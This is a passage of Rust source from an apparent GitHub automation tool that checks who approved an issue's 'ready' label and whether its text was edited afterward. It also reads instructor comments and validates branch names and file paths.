    }
    Ok(rows)
}

struct IssueChange<'a> {
    renamed: bool,
    at: &'a str,
    who: Option<&'a Actor>,
}

fn issue_changes<'a>(
    found: &'a ApprovalIssue,
    since: &str,
    instructors: &[String],
) -> Vec<IssueChange<'a>> {
    let edits = found.user_content_edits.nodes.iter().rev();
    let edits = edits.map(|edit| IssueChange {
        renamed: false,
        at: &edit.edited_at,
        who: edit.editor.as_ref(),
    });
    let renames = found.timeline_items.nodes.iter().filter_map(|event| {
        let TimelineNode::RenamedTitleEvent(rename) = event else {
            return None;
        };
        Some(IssueChange {
            renamed: true,
            at: &rename.created_at,
            who: rename.actor.as_ref(),
        })
    });
    edits
        .chain(renames)
        .filter(|change| {
            change.at >= since
                && (change.who.is_none() || is_human_instructor(change.who, instructors))
        })
        .collect()
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Word {
    pub key: String,
    pub text: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WordsRead {
    pub words: Vec<Word>,
    pub ready_shown: bool,
}

pub fn instructor_words<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    pr: u64,
    instructors: &[String],
) -> Result<WordsRead, TrackerError> {
    let mut words = Vec::new();
    for (kind, path) in lists_of(repo, pr) {
        let rows = counted(written_rows(gh, path)?, instructors);
        let edited = if kind == REVIEW {
            review_edits(gh, &rows)?
        } else {
            HashMap::new()
        };
        for row in &rows {
            words.push(row.word(kind, "the pull request", &edited)?);
        }
    }
    let on_the_issue = counted(written_rows(gh, issue_list(repo, issue))?, instructors);
    let found = read_history(gh, repo, issue)?;
    let since = first_ready(&found).unwrap_or_default();
    let name = issue_name(issue);
    for row in &on_the_issue {
        if row.updated_at.as_deref().is_none_or(|at| at >= since) {
            words.push(row.word(COMMENT, &name, &HashMap::new())?);
        }
    }
    let changed = words_of_the_issue(&found, issue, instructors);
    words.extend(changed.words);
    Ok(WordsRead {
        words,
        ready_shown: changed.ready_shown,
    })
}

pub fn words_of_the_issue(found: &ApprovalIssue, issue: u64, instructors: &[String]) -> WordsRead {
    let ready = first_ready(found);
    let since = ready.unwrap_or_default();
    let name = issue_name(issue);
    let mut words = Vec::new();
    let mut told: HashMap<String, u32> = HashMap::new();
    for change in issue_changes(found, since, instructors) {
        let (kind, verb) = if change.renamed {
            ("title", "renamed")
        } else {
            ("body", "edited")
        };
        let mut key = format!("{kind}:{issue}@{}", change.at);
        let times = told.entry(key.clone()).or_default();
        *times += 1;
        if *times > 1 {
            key.push_str(&format!("#{times}"));
        }
        let who = change.who.map_or(UNNAMED, |actor| &actor.login);
        words.push(Word {
            key,
            text: format!("{who} {verb} {name}."),
        });
    }
    if !edits_whole_since(found, since) {
        words.push(Word {
            key: format!(
                "edits:{issue}@{}#{}",
                found.last_edited_at.as_deref().unwrap_or("unknown"),
                found.user_content_edits.total_count
            ),
            text: format!("GitHub does not show every edit of {name}."),
        });
    }
    WordsRead {
        words,
        ready_shown: ready.is_some(),
    }
}

fn issue_name(issue: u64) -> String {
    format!("issue #{issue}")
}

const UNNAMED: &str = "Somebody GitHub does not name";

fn counted(mut rows: Vec<Written>, instructors: &[String]) -> Vec<Written> {
    rows.retain(|row| row.is_theirs(instructors) || row.carries_a_decision());
    rows
}

fn review_edits<G: Gh + ?Sized>(
    gh: &G,
    rows: &[Written],
) -> Result<HashMap<String, Option<String>>, TrackerError> {
    let ids: Vec<&str> = rows
        .iter()
        .filter_map(|row| row.node_id.as_deref())
        .collect();
    let mut edited = HashMap::new();
    for (id, editors) in comment_editors(gh, &ids)? {
        if let Some(at) = &editors.last_edited_at {
            require_utc_second(&graphql_args(), "lastEditedAt", at)?;
        }
        edited.insert(id, editors.last_edited_at);
    }
    Ok(edited)
}

fn first_ready(issue: &ApprovalIssue) -> Option<&str> {
    let timeline = &issue.timeline_items;
    if is_cut_off(timeline.total_count, timeline.nodes.len()) {
        return None;
    }
    let applied = timeline.nodes.iter().filter_map(|event| match event {
        TimelineNode::LabeledEvent(change) if change.label.name == State::Ready.label() => {
            Some(change.created_at.as_str())
        }
        _ => None,
    });
    applied.min()
}

fn attempt_of<G: Gh + ?Sized>(gh: &G, path: String) -> Option<(String, u64)> {
    let args = vec![
        "api".to_string(),
        path,
        "--jq".into(),
        "{status, run_attempt}".into(),
    ];
    let raw: RawAttempt = gh_json(gh, &args, "an object with a status and an attempt").ok()?;
    Some((raw.status?, raw.run_attempt?))
}

fn rerun_pending<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    statuses: Vec<CheckStatus>,
) -> Vec<CheckStatus> {
    let mut runs: std::collections::BTreeMap<u64, Option<(String, u64)>> =
        std::collections::BTreeMap::new();
    statuses
        .into_iter()
        .map(|status| {
            if status.state != CheckState::Failed {
                return status;
            }
            let Some((run, job)) = status.url.as_deref().and_then(|url| actions_job(repo, url))
            else {
                return status;
            };
            let latest = runs
                .entry(run)
                .or_insert_with(|| attempt_of(gh, format!("repos/{repo}/actions/runs/{run}")))
                .clone();
            let Some((run_status, run_attempt)) = latest else {
                return status;
            };
            if !matches!(
                run_status.as_str(),
                "queued" | "in_progress" | "waiting" | "requested" | "pending"
            ) {
                return status;
            }
            match attempt_of(gh, format!("repos/{repo}/actions/jobs/{job}")) {
                Some((_, job_attempt)) if run_attempt > job_attempt => CheckStatus {
                    state: CheckState::Pending,
                    conclusion: run_status,
                    ..status
                },
                _ => status,
            }
        })
        .collect()
}

/// The repo's default branch.
pub fn default_branch<G: Gh + ?Sized>(gh: &G, repo: &str) -> Result<String, TrackerError> {
    let args = vec!["api".to_string(), format!("repos/{repo}")];
    let view: RawRepoView = gh_json(gh, &args, "an object with the repo's default branch")?;
    match view.default_branch {
        Some(branch) if !branch.is_empty() => Ok(branch),
        _ => Err(parse_error(
            &args,
            "an object with the repo's default branch (it had none)",
        )),
    }
}

/// The full commit id at the tip of `branch`.
pub fn branch_tip<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    branch: &str,
) -> Result<String, TrackerError> {
    let Some(encoded) = encode_branch(branch) else {
        return Err(invalid_argument(
            branch,
            "a branch name without empty or dot segments",
        ));
    };
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/git/ref/heads/{encoded}"),
    ];
    let view: RawRefView = gh_json(gh, &args, "an object with the commit the ref points at")?;
    if view.object.kind != "commit" || !is_commit_id(&view.object.sha) {
        return Err(parse_error(
            &args,
            "a commit and its full 40 or 64 digit id",
        ));
    }
    Ok(view.object.sha)
}

/// The text of the file at `path` in the commit `sha`.
pub fn file_at<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    path: &str,
    sha: &str,
) -> Result<String, TrackerError> {
    if !is_plain_file_path(path) {
        return Err(invalid_argument(path, "a plain file path"));
    }
    if !is_commit_id(sha) {
        return Err(invalid_argument(sha, "a full commit id"));
    }
    let args = vec![
        "api".to_string(),
        format!("repos/{repo}/contents/{path}?ref={sha}"),
    ];
    let file: RawFileView = gh_json(gh, &args, "an object describing a file")?;
    let bad = |why: &str| parse_error(&args, &format!("a regular file read whole ({why})"));
    if file.kind != "file" {
        return Err(bad("it is not a regular file"));
    }
    if file.size > MAX_FILE_BYTES {
        return Err(bad("it is too big"));
    }
    if file.encoding.as_deref() != Some("base64") {
        return Err(bad("its content did not come as base64"));
    }
    let Some(bytes) = crate::base64::decode(file.content.as_deref().unwrap_or("")) else {
        return Err(bad("its content is not valid base64"));
    };
    if bytes.len() as u64 != file.size {
        return Err(bad("its content is not as long as its size says"));
    }
    String::from_utf8(bytes).map_err(|_| bad("it is not UTF-8"))
}

/// Whether `branch` can be a path under `refs/heads/` in the API: no empty or dot segment.
/// `branch_tip` refuses any other name; a caller that wants its own words for the refusal
/// asks this first.
pub fn is_branch_path(branch: &str) -> bool {
    !branch
        .split('/')
        .any(|part| part.is_empty() || part == "." || part == "..")
}

/// Whether `name` can go into a ref the factory passes to git: not empty, not an option, no
/// whitespace or control character, no `..`.
pub fn is_plain_ref_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && !name.contains("..")
        && !name.chars().any(|c| c.is_whitespace() || c.is_control())
}

/// Whether `branch` can be written into a command a session runs (`git push origin
/// HEAD:<branch>` in a launch message): only the characters of an ordinary branch name, not an
/// option, no `..`. Stricter than [`is_plain_ref_name`], which only keeps a name safe as one
/// argument to git.
pub fn is_safe_branch_name(branch: &str) -> bool {
    !branch.is_empty()
        && branch
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'/' | b'.' | b'_' | b'-'))
        && !branch.starts_with('-')
        && !branch.contains("..")
}

// Approval history, issue activity and pull request feedback.

/// How many label events and body edits the approval query asks for. A history this long may be
/// cut off.
pub const HISTORY_PAGE: usize = 100;

/// Any comment containing one of these was written by the factory: the runner's markers, and
/// Foundry's own (such as its claim comment).
const MARKER_PREFIXES: [&str; 7] = [
    "<!-- softfac",
    "<!-- foundry:",
    "<!-- foundry-director",
    "<!-- foundry-arbiter ",
    "<!-- foundry-council",
    "<!-- foundry-merged",
    crate::factory::decision::MARKER_PREFIX,
];

/// Whether `body` was written by the factory.
pub(crate) fn is_factory_comment(body: &str) -> bool {
    MARKER_PREFIXES.iter().any(|prefix| body.contains(prefix))
}

/// Who applied the issue's labels, who renamed it and who edited its body. `last: 100` of the
/// timeline items is the newest 100 (GitHub lists them oldest first), and
/// `userContentEdits(first: 100)` is the newest 100 edits (it lists newest first). Titles are
/// not asked for. `__typename` on an actor tells a person from a GitHub App.
pub const APPROVAL_QUERY: &str = concat!(
    "query($owner: String!, $name: String!, $number: Int!) { ",
    "repository(owner: $owner, name: $name) { issue(number: $number) { ",
    "timelineItems(itemTypes: [LABELED_EVENT, UNLABELED_EVENT, RENAMED_TITLE_EVENT], last: 100) { ",
    "totalCount nodes { ",
    "__typename ",
    "... on LabeledEvent { createdAt actor { __typename login } label { name } } ",
    "... on UnlabeledEvent { createdAt actor { __typename login } label { name } } ",
    "... on RenamedTitleEvent { createdAt actor { __typename login } } } } ",
    "lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }",
);

/// The issue's body and who edited it last, with the history of its edits (newest first).
/// Comments are read separately, from REST.
pub const ACTIVITY_QUERY: &str = concat!(
    "query($owner: String!, $name: String!, $number: Int!) { ",
    "repository(owner: $owner, name: $name) { issue(number: $number) { ",
    "body lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }",
);

/// Who edited comments, by node id, up to 100 ids in one call: the last editor and the last 100
/// edits of each. `Comment` is the interface that an issue comment implements. REST names only
/// the author, and anyone with write access can edit another person's comment. An id of a
/// comment that is gone answers `null`.
pub const COMMENT_EDITOR_QUERY: &str = concat!(
    "query($ids: [ID!]!) { nodes(ids: $ids) { ",
    "... on Comment { id lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 100) { totalCount nodes { editedAt editor { __typename login } } } } } }",
);

/// How many ids one [`COMMENT_EDITOR_QUERY`] call carries: the most `nodes` accepts.
const COMMENT_EDITOR_IDS: usize = 100;

/// The most pages of 50 reviews one feedback read takes: the newest and up to 19 earlier (20
/// points). 1,000 reviews is far past the factory's scale, so going on is GitHub misbehaving
/// and must not hold the pass open. A read pages back only to the last read that found nothing
/// new, so the limit is hit only by over 1,000 reviews between two such reads, and then every
/// read fails.
pub const REVIEW_PAGE_LIMIT: usize = 20;

/// The most pages of 100 conversation comments one feedback read takes, as for reviews: 2,000
/// comments between two reads is GitHub misbehaving, and then every read fails.
pub const COMMENT_PAGE_LIMIT: usize = 20;

/// The newest 50 reviews with the first 50 diff comments each, and the newest 100 conversation
/// comments. `totalCount` and `pageInfo { startCursor }` on each let `pr_feedback` page back
/// ([`REVIEWS_BEFORE_QUERY`], [`COMMENTS_BEFORE_QUERY`]); softfac reads only the newest 100
/// comments.
/// `userContentEdits(first: 20)` keeps the nested query within GitHub's node limit; a longer
/// history is cut off and untrusted. Inline editors: [`COMMENT_EDITOR_QUERY`]. Priced at 2
/// points.
pub const PR_FEEDBACK_QUERY: &str = concat!(
    "query($owner: String!, $name: String!, $number: Int!) { ",
    "repository(owner: $owner, name: $name) { pullRequest(number: $number) { ",
    "reviews(last: 50) { totalCount pageInfo { startCursor } nodes { ",
    "fullDatabaseId state body submittedAt author { __typename login } ",
    "lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } ",
    "comments(first: 50) { totalCount nodes { id fullDatabaseId body path line originalLine author { __typename login } ",
    "lastEditedAt } } } } ",
    "comments(last: 100) { totalCount pageInfo { startCursor } nodes { ",
    "fullDatabaseId body createdAt author { __typename login } ",
    "lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } } } } } }",
);

/// The 50 reviews before the cursor `$before`, oldest first: the page [`PR_FEEDBACK_QUERY`] cut
/// off. The review fields are the same as there, and cost the same (1 point).
pub const REVIEWS_BEFORE_QUERY: &str = concat!(
    "query($owner: String!, $name: String!, $number: Int!, $before: String!) { ",
    "repository(owner: $owner, name: $name) { pullRequest(number: $number) { ",
    "reviews(last: 50, before: $before) { totalCount pageInfo { startCursor } nodes { ",
    "fullDatabaseId state body submittedAt author { __typename login } ",
    "lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } ",
    "comments(first: 50) { totalCount nodes { id fullDatabaseId body path line originalLine author { __typename login } ",
    "lastEditedAt } } } } } } }",
);

/// The 100 conversation comments before the cursor `$before`, oldest first: the page
/// [`PR_FEEDBACK_QUERY`] cut off. The comment fields are the same as there (1 point).
pub const COMMENTS_BEFORE_QUERY: &str = concat!(
    "query($owner: String!, $name: String!, $number: Int!, $before: String!) { ",
    "repository(owner: $owner, name: $name) { pullRequest(number: $number) { ",
    "comments(last: 100, before: $before) { totalCount pageInfo { startCursor } nodes { ",
    "fullDatabaseId body createdAt author { __typename login } ",
    "lastEditedAt editor { __typename login } ",
    "userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } } } } } }",
);

/// Who did something. `typename` is only there when the query asked for it; a rule that wants
/// a person needs a `User`.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
pub struct Actor {
    #[serde(rename = "__typename", default)]
    pub typename: Option<String>,
    pub login: String,
}

/// One entry of an edit history: when, and by whom (`None`: a deleted account).
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct EditEntry {
    pub edited_at: String,
    #[serde(default)]
    pub editor: Option<Actor>,
}

/// An edit history, newest first, with GitHub's count of all of it.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct EditHistory {
    pub total_count: u64,
    pub nodes: Vec<EditEntry>,
}

#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
pub struct LabelName {
    pub name: String,
}

/// A label applied or removed.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct LabelChange {
    pub created_at: String,
    #[serde(default)]
    pub actor: Option<Actor>,
    pub label: LabelName,
}

/// A title renamed. Only who and when are asked for, never the titles.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Rename {
    pub created_at: String,
    #[serde(default)]
    pub actor: Option<Actor>,
}

/// One label event or title rename; a node of any other type is an answer this module cannot
/// read.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(tag = "__typename")]
pub enum TimelineNode {
    LabeledEvent(LabelChange),
    UnlabeledEvent(LabelChange),
    RenamedTitleEvent(Rename),
}

impl TimelineNode {
    fn created_at(&self) -> &str {
        match self {
            TimelineNode::LabeledEvent(change) | TimelineNode::UnlabeledEvent(change) => {
                &change.created_at
            }
            TimelineNode::RenamedTitleEvent(rename) => &rename.created_at,
        }
    }
}

/// The timeline page: the newest events, oldest first, with GitHub's count of all of them.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Timeline {
    pub total_count: u64,
    pub nodes: Vec<TimelineNode>,
}

/// GitHub's answer about an issue's label events and edit history.
#[derive(Clone, Debug, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalIssue {
    pub timeline_items: Timeline,
    #[serde(default)]
    pub last_edited_at: Option<String>,
    #[serde(default)]
    pub editor: Option<Actor>,
    pub user_content_edits: EditHistory,
}

#[derive(serde::Deserialize)]
struct ApprovalAnswer {
    data: ApprovalData,
}

#[derive(serde::Deserialize)]
struct ApprovalData {
    repository: ApprovalRepository,
}

#[derive(serde::Deserialize)]
struct ApprovalRepository {
    issue: ApprovalIssue,
}

/// An instructor who is a person: GitHub says the actor is a `User`. A GitHub App's GraphQL
/// login can lack the `[bot]` suffix, so a login that matches an instructor is not enough.
pub fn is_human_instructor(actor: Option<&Actor>, instructors: &[String]) -> bool {
    actor.is_some_and(|actor| {
        actor.typename.as_deref() == Some("User") && is_instructor(Some(&actor.login), instructors)
    })
}

/// Whether `login`, given by a read with GraphQL's `__typename` `typename` when it asked for one,
/// is the GitHub App whose bot login is `bot` (`<slug>[bot]`, as the minter gives it). GitHub
/// spells one App three ways: `<slug>[bot]` in REST, `app/<slug>` in `gh pr list` and the
/// factory's own listings, and the bare `<slug>` in GraphQL, where only `__typename: Bot` tells
/// it from a person of that login. Logins match without case. A `bot` with no slug before
/// `[bot]` is no App's, so nothing matches it.
pub fn is_app_bot(login: &str, typename: Option<&str>, bot: &str) -> bool {
    let Some(slug) = bot.strip_suffix("[bot]").filter(|slug| !slug.is_empty()) else {
        return false;
    };
    if typename == Some("User") {
        return false;
    }
    login.eq_ignore_ascii_case(bot)
        || login
            .strip_prefix("app/")
            .is_some_and(|named| named.eq_ignore_ascii_case(slug))
        || (typename == Some("Bot") && login.eq_ignore_ascii_case(slug))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct FactoryIdentity {
    pub logins: Vec<String>,
    pub bots: Vec<String>,
}

impl FactoryIdentity {
    pub fn is_factory(&self, author: &str, typename: Option<&str>) -> bool {
        (typename != Some("Bot") && self.is_own_login(author))
            || self
                .bots
                .iter()
                .any(|bot| is_app_bot(author, typename, bot))
    }

    pub fn is_own_comment(&self, author: Option<&str>) -> bool {
        author.is_some_and(|author| self.is_factory(author, None))
    }

    pub fn is_own_login(&self, login: &str) -> bool {
        crate::secrets::lists_login(&self.logins, login)
    }
}

/// Whose label approves an issue and whose edit or rename leaves its text approved: a human
/// instructor ([`is_human_instructor`]), or one of the GitHub App bots `bots`, which are the
/// factory itself. Any other App, one named like an instructor among them, is neither. Issue
/// #454 asks for the bot's label to approve; who may act as the bot is #455's (the switch onto
/// the App).
fn approves(actor: Option<&Actor>, instructors: &[String], bots: &[String]) -> bool {
    is_human_instructor(actor, instructors)
        || actor.is_some_and(|actor| own_app(actor, bots).is_some())
}

fn own_app<'a>(actor: &Actor, bots: &'a [String]) -> Option<&'a String> {
    bots.iter()
        .find(|bot| is_app_bot(&actor.login, actor.typename.as_deref(), bot))
}

/// Whether a page may leave out older entries: it is full, or GitHub counts more than it holds.
fn is_cut_off(total_count: u64, shown: usize) -> bool {
    shown >= HISTORY_PAGE || total_count > shown as u64
}

/// Whether the timeline page shows every event at or after `since`: not cut off, or its oldest
/// is before `since`.
pub fn timeline_reaches(issue: &ApprovalIssue, since: &str) -> bool {
    let timeline = &issue.timeline_items;
    !is_cut_off(timeline.total_count, timeline.nodes.len())
        || timeline
            .nodes
            .first()
            .is_some_and(|oldest| oldest.created_at() < since)
}

/// Whether the newest history entry is the last edit, by the last editor.
fn newest_is_last_edit(
    edits: &EditHistory,
    last_edited_at: Option<&str>,
    editor: Option<&Actor>,
) -> bool {
    let Some(last) = last_edited_at else {
        return true;
    };
    edits.nodes.first().is_some_and(|newest| {
        newest.edited_at == last
            && newest.editor.as_ref().map(|actor| &actor.login) == editor.map(|actor| &actor.login)
    })
}

/// Whether the body's edit history can be trusted for every edit at or after `since`: the
/// entries come newest first, so when it is cut off the oldest one shown must be before `since`.
fn edits_whole_since(issue: &ApprovalIssue, since: &str) -> bool {
    body_edits_whole_since(
        &issue.user_content_edits,
        issue.last_edited_at.as_deref(),
        issue.editor.as_ref(),
        since,
    )
}

fn body_edits_whole_since(
    edits: &EditHistory,
    last_edited_at: Option<&str>,
    editor: Option<&Actor>,
    since: &str,
) -> bool {
    let reaches_back = !is_cut_off(edits.total_count, edits.nodes.len())
        || edits
            .nodes
            .last()
            .is_some_and(|oldest| oldest.edited_at.as_str() < since);
    reaches_back && newest_is_last_edit(edits, last_edited_at, editor)
}

/// [`TextCheck`] with `Unjudged` split by the history that is short, so a refusal can name it.
/// A cut-off edit history wins when the timeline is short too.
enum TextVerdict {
    Unchanged,
    Changed,
    EditsCut,
    TimelineShort,
}

/// Judges every body edit and title rename with time at or after `since`: each must be an
/// instructor's or one of the App bots `bots`' ([`approves`]). A moment in the same second
/// counts as after, because timestamps have no finer order. `reaches` says the renames on the
/// timeline page cover everything at or after `since`.
pub fn text_changes_since(
    issue: &ApprovalIssue,
    since: &str,
    instructors: &[String],
    bots: &[String],
    reaches: bool,
) -> TextCheck {
    match judge_text(issue, since, instructors, bots, reaches) {
        TextVerdict::Unchanged => TextCheck::Unchanged,
        TextVerdict::Changed => TextCheck::Changed,
        TextVerdict::EditsCut | TextVerdict::TimelineShort => TextCheck::Unjudged,
    }
}

/// [`text_changes_since`], saying which history left the text unjudged.
fn judge_text(
    issue: &ApprovalIssue,
    since: &str,
    instructors: &[String],
    bots: &[String],
    reaches: bool,
) -> TextVerdict {
    let edit_by_stranger = issue.user_content_edits.nodes.iter().any(|edit| {
        edit.edited_at.as_str() >= since && !approves(edit.editor.as_ref(), instructors, bots)
    });
    let rename_by_stranger = issue.timeline_items.nodes.iter().any(|event| match event {
        TimelineNode::RenamedTitleEvent(rename) => {
            rename.created_at.as_str() >= since
                && !approves(rename.actor.as_ref(), instructors, bots)
        }
        _ => false,
    });
    if edit_by_stranger || rename_by_stranger {
        TextVerdict::Changed
    } else if !edits_whole_since(issue, since) {
        TextVerdict::EditsCut
    } else if !reaches {
        TextVerdict::TimelineShort
    } else {
        TextVerdict::Unchanged
    }
}

/// Whether the factory may build the issue: an instructor (only ever a `User`) or one of the
/// App bots `bots` applied the `ready` label in force now, and every body edit and title rename
/// from that second on was an instructor's or a bot's. Only the newest timeline page is read:
/// it holds the label in force and all after it, a full page without it is
/// `label-history-incomplete`, and a page that may hide a rename in the label's second leaves
/// the text unjudged. Label names match exactly; times compare as text.
pub fn judge_approval(
    issue: &ApprovalIssue,
    ready: &str,
    instructors: &[String],
    bots: &[String],
) -> Approval {
    let mut in_force: Option<&LabelChange> = None;
    for event in &issue.timeline_items.nodes {
        match event {
            TimelineNode::LabeledEvent(change) if change.label.name == ready => {
                in_force = Some(change);
            }
            TimelineNode::UnlabeledEvent(change) if change.label.name == ready => {
                in_force = None;
            }
            _ => {}
        }
    }
    judge_chosen_label(issue, in_force, instructors, bots)
}

/// The approval a claim was made on, judged after the claim removed `ready`: [`judge_approval`]'s
/// checks, made as of the claim rather than now. Only the label's newest event is judged. A
/// removal by the factory is the claim's, and the label it took off is the event before it; a label
/// still on is the approval, as when the claim's removal is not on the timeline. Any other
/// newest event (a removal by anyone else, a removal after a removal, or none) approves nothing,
/// refused as [`judge_approval`] refuses a label it does not find. The text is judged from the
/// label's second on, and a timeline page that may hide a rename in that second leaves it
/// unjudged.
pub fn judge_claimed_approval(
    issue: &ApprovalIssue,
    ready: &str,
    identity: &FactoryIdentity,
    instructors: &[String],
) -> Approval {
    // The label's events, newest first: `true` for applied, `false` for removed.
    let mut events = issue
        .timeline_items
        .nodes
        .iter()
        .rev()
        .filter_map(|node| match node {
            TimelineNode::LabeledEvent(change) if change.label.name == ready => {
                Some((true, change))
            }
            TimelineNode::UnlabeledEvent(change) if change.label.name == ready => {
                Some((false, change))
            }
            _ => None,
        });
    let label = match events.next() {
        Some((true, label)) => Some(label),
        Some((false, removal))
            if removal.actor.as_ref().is_some_and(|actor| {
                identity.is_factory(&actor.login, actor.typename.as_deref())
            }) =>
        {
            match events.next() {
                Some((true, label)) => Some(label),
                _ => None,
            }
        }
        _ => None,
    };
    judge_chosen_label(issue, label, instructors, &identity.bots)
}

/// What both judges decide once they have chosen the label (or found none): a missing label is
/// `label-history-incomplete` on a full page of a longer history and `label-not-found`
/// otherwise; a label applied by anyone but a human instructor or the project's App bot is
/// refused; and every body edit and title rename from the label's second on must be an
/// instructor's or the bot's, with a timeline page that may hide a rename in that second refused
/// as `timeline-short-of-label` (when the body's edit history is whole) and a cut-off edit
/// history as `edit-history-incomplete`.
fn judge_chosen_label(
    issue: &ApprovalIssue,
    label: Option<&LabelChange>,
    instructors: &[String],
    bots: &[String],
) -> Approval {
    let Some(label) = label else {
        let timeline = &issue.timeline_items;
        let cut_off =
            timeline.nodes.len() >= HISTORY_PAGE && timeline.total_count > HISTORY_PAGE as u64;
        return Approval::Refused(if cut_off {
            Refusal::LabelHistoryIncomplete
        } else {
            Refusal::LabelNotFound
        });
    };
    let labeled_at = label.created_at.clone();
    let actor = label.actor.as_ref();
    let Some(applied_by) = actor.filter(|actor| approves(Some(actor), instructors, bots)) else {
        return Approval::Refused(Refusal::LabeledByNonInstructor {
            by: actor.map(|actor| actor.login.clone()),
            labeled_at,
        });
    };
    // The page may be cut off just after the label, hiding a rename in its second.
    let reaches = timeline_reaches(issue, &labeled_at);
    match judge_text(issue, &labeled_at, instructors, bots, reaches) {
        TextVerdict::Changed => Approval::Refused(Refusal::EditedAfterLabel { labeled_at }),
        TextVerdict::EditsCut => Approval::Refused(Refusal::EditHistoryIncomplete { labeled_at }),
        TextVerdict::TimelineShort => {
            Approval::Refused(Refusal::TimelineShortOfLabel { labeled_at })
        }
        TextVerdict::Unchanged => Approval::Approved {
            labeled_at,
            labeled_by: approver(applied_by, instructors, bots),
        },
    }
}

/// Who the approval names for `actor`, whose label [`approves`]: an instructor by their login,
/// and an App bot of `bots` as its bot login (`<slug>[bot]`), never as the bare slug GraphQL gives,
/// which a person's login could also be.
fn approver(actor: &Actor, instructors: &[String], bots: &[String]) -> String {
    match own_app(actor, bots) {
        Some(bot) if !is_human_instructor(Some(actor), instructors) => bot.clone(),
        _ => actor.login.clone(),
    }
}

/// Whether anyone, an instructor included, edited the body or renamed the title at or after
/// `since`. A timeline page that may hide a rename at or after the moment counts as a change.
pub fn edited_since(issue: &ApprovalIssue, since: &str) -> bool {
    let edited = issue
        .last_edited_at
        .as_deref()
        .is_some_and(|edited_at| edited_at >= since);
    let renamed = issue.timeline_items.nodes.iter().any(|event| match event {
        TimelineNode::RenamedTitleEvent(rename) => rename.created_at.as_str() >= since,
        _ => false,
    });
    edited || renamed || !timeline_reaches(issue, since)
}

/// Runs the approval query for the issue and checks every timestamp in the answer.
fn read_history<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
) -> Result<ApprovalIssue, TrackerError> {
    let args = issue_query_args(repo, APPROVAL_QUERY, issue)?;
    let answer: ApprovalAnswer = gh_json(gh, &args, "a GraphQL response with the issue")?;
    let found = answer.data.repository.issue;
    let times = found
        .timeline_items
        .nodes
        .iter()
        .map(TimelineNode::created_at)
        .chain(
            found
                .user_content_edits
                .nodes
                .iter()
                .map(|edit| edit.edited_at.as_str()),
        )
        .chain(found.last_edited_at.as_deref());
    for at in times {
        require_utc_second(&args, "a timestamp", at)?;
    }
    Ok(found)
}

#[derive(serde::Deserialize)]
struct TypedCommentRow {
    #[serde(default)]
    node_id: Option<String>,
    #[serde(default)]
    user: Option<TypedUserRow>,
    #[serde(default)]
    body: Option<String>,
    created_at: String,
    #[serde(default)]
    updated_at: Option<String>,
}

#[derive(serde::Deserialize)]
struct TypedUserRow {
    login: String,
    #[serde(rename = "type")]
    typename: String,
}

pub fn typed_comments<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
) -> Result<Vec<crate::factory::council::Comment>, TrackerError> {
    let args = super::write::comments_call(repo, issue);
    let rows: Vec<TypedCommentRow> =
        gh_pages(gh, &args, "JSON arrays of comments with the author's type")?;
    rows.into_iter()
        .map(|row| {
            let at_ms = utc_ms(&args, "created_at", &row.created_at)?;
            let (author, typename) = match row.user {
                Some(user) => (Some(user.login), user.typename),
                None => (None, String::new()),
            };
            Ok(crate::factory::council::Comment {
                author,
                typename,
                at_ms,
                body: row.body.unwrap_or_default(),
            })
        })
        .collect()
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct InstructorComment {
    pub author: String,
    pub written_at: String,
    pub edited_at: Option<String>,
    pub body: String,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct InstructorComments {
    pub comments: Vec<InstructorComment>,
    pub body_edited_at: Option<String>,
}

pub fn instructor_comments<G: Gh + ?Sized>(
    gh: &G,
    repo: &str,
    issue: u64,
    instructors: &[String],
) -> Result<InstructorComments, TrackerError> {
    let args = super::write::comments_call(repo, issue);
    let rows: Vec<TypedCommentRow> =
        gh_pages(gh, &args, "JSON arrays of comments with the author's type")?;
    let mut written: Vec<(&TypedCommentRow, &str, &str)> = rows
        .iter()
        .filter_map(|row| {
            let user = row.user.as_ref()?;
            let body = row.body.as_deref().unwrap_or_default();
            is_instructor_comment(&user.login, &user.typename, body, instructors).then_some((
                row,
                user.login.as_str(),
                body,
            ))
        })
        .collect();
    for (row, ..) in &written {
        require_utc_second(&args, "created_at", &row.created_at)?;
    }
    written.sort_by_key(|(row, ..)| row.created_at.as_str());
